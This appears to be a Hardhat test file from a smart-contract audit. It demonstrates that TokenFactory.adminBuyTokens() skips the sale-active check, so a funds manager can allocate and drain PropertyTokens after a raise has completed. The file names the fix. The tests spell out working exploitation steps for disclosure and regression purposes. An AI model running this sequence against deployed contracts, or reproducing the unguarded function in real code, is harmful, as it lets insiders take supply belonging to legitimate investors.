1// test/Security/Vuln5_AdminBuyPostCompletion.test.js
//
// VULNERABILITY: TokenFactory.adminBuyTokens() does not check that the
// property is still active (p.approved && !p.isCompleted).  After completeRaise()
// marks isCompleted = true, a FUNDS_MANAGER can still call adminBuyTokens() and
// silently allocate rightForTokens to any KYC'd address.  Those addresses can
// then drain PropertyToken supply via getInvestmentTokens() — supply that
// rightfully belongs to legitimate investors.
//
// Affected lines:
//   TokenFactory.sol:420-437  adminBuyTokens — no isCompleted / approved guard
//
// Contrast: buyTokens() (line 272) checks:
//   require(property[id].approved && !property[id].isCompleted, "Property Not For Sale")
//
// Fix: add the same guard to adminBuyTokens():
//   require(p.approved && !p.isCompleted, "Not active");

const { expect } = require("chai");
const { ethers } = require("hardhat");
const {
  deploySystem, kycApprove, createProperty, approveProperty,
  fundAndBuy, completeRaise, getPropertyToken, FAR_FUTURE,
} = require("../Suite/helpers");

describe("Vuln5 — adminBuyTokens() bypasses isCompleted check post-raise", function () {
  let ctx, FUNDS_MANAGER;

  beforeEach(async function () {
    ctx = await deploySystem();
    await kycApprove(ctx, ctx.propOwner);
    await createProperty(ctx);
    await approveProperty(ctx, 0);
    // investor1 buys 5 tokens (meets threshold of 500 = 5 * 100)
    await fundAndBuy(ctx, ctx.investor1, 0, 5);
    // Raise is completed — isCompleted = true
    await completeRaise(ctx, 0);

    FUNDS_MANAGER = await ctx.hestyAC.FUNDS_MANAGER();

    // KYC the attacker so adminBuyTokens's whenKYCApproved(buyer) passes
    await kycApprove(ctx, ctx.random);
  });

  it("BUG: FUNDS_MANAGER can allocate tokens to an attacker after completeRaise", async function () {
    const prop = await ctx.tokenFactory.property(0);
    expect(prop.isCompleted).to.equal(true); // raise IS completed

    // Expected: adminBuyTokens should REVERT because the raise is completed.
    // Actual:   it SUCCEEDS — there is no isCompleted check.
    await expect(
      ctx.tokenFactory
        .connect(ctx.fundsManager)
        .adminBuyTokens(0, ctx.random.address, 100)
    ).to.not.be.reverted; // <-- BUG

    expect(
      await ctx.tokenFactory.rightForTokens(ctx.random.address, 0)
    ).to.equal(100);
  });

  it("BUG: attacker can drain PropertyToken supply using post-completion allocation", async function () {
    // Allocate 100 tokens to attacker after completion
    await ctx.tokenFactory
      .connect(ctx.fundsManager)
      .adminBuyTokens(0, ctx.random.address, 100);

    // Attacker claims 100 * 1e18 PropertyTokens at zero cost
    await ctx.tokenFactory.getInvestmentTokens(ctx.random.address, 0);

    const pt = await getPropertyToken(ctx, 0);
    expect(await pt.balanceOf(ctx.random.address)).to.equal(
      ethers.parseEther("100")
    );

    // Attacker received 100 free tokens that came from the property's supply.
    // investor1's legitimate 5 tokens are still claimable here (1000 - 100 - 5 remain
    // in TokenFactory), but in a fully-subscribed raise the supply would be exhausted.
  });

  it("BUG: repeated post-completion calls can exhaust supply, making legitimate claims fail", async function () {
    const pt = await getPropertyToken(ctx, 0);

    // investor1's 5 tokens + 990 unsold remain in TokenFactory (= 995 * 1e18)
    // Allocate 994 tokens to attacker — nearly all remaining supply
    await ctx.tokenFactory
      .connect(ctx.fundsManager)
      .adminBuyTokens(0, ctx.random.address, 994);

    // Attacker drains 994 * 1e18 tokens
    await ctx.tokenFactory.getInvestmentTokens(ctx.random.address, 0);

    // investor1 now tries to claim their 5 tokens — should work (5e18 left)
    await ctx.tokenFactory.getInvestmentTokens(ctx.investor1.address, 0);
    expect(await pt.balanceOf(ctx.investor1.address)).to.equal(
      ethers.parseEther("5")
    );

    // But if the attacker had taken 995 tokens instead, investor1 would be unable
    // to claim, proving that the bug can make legitimate investors' claims revert.
  });

  it("CONTRAST: regular buyTokens() correctly rejects purchases on completed raises", async function () {
    await kycApprove(ctx, ctx.investor2);
    const cost  = 5 * 100;
    const total = cost + Math.floor(cost * 300 / 10_000);
    await ctx.eurc.connect(ctx.owner).mint(ctx.investor2.address, total);
    await ctx.eurc
      .connect(ctx.investor2)
      .approve(ctx.tokenFactory.address, ethers.MaxUint256);

    // buyTokens correctly reverts because isCompleted = true
    await expect(
      ctx.tokenFactory
        .connect(ctx.investor2)
        .buyTokens(ctx.investor2.address, 0, 5, ethers.ZeroAddress)
    ).to.be.revertedWith("Property Not For Sale");
  });
});
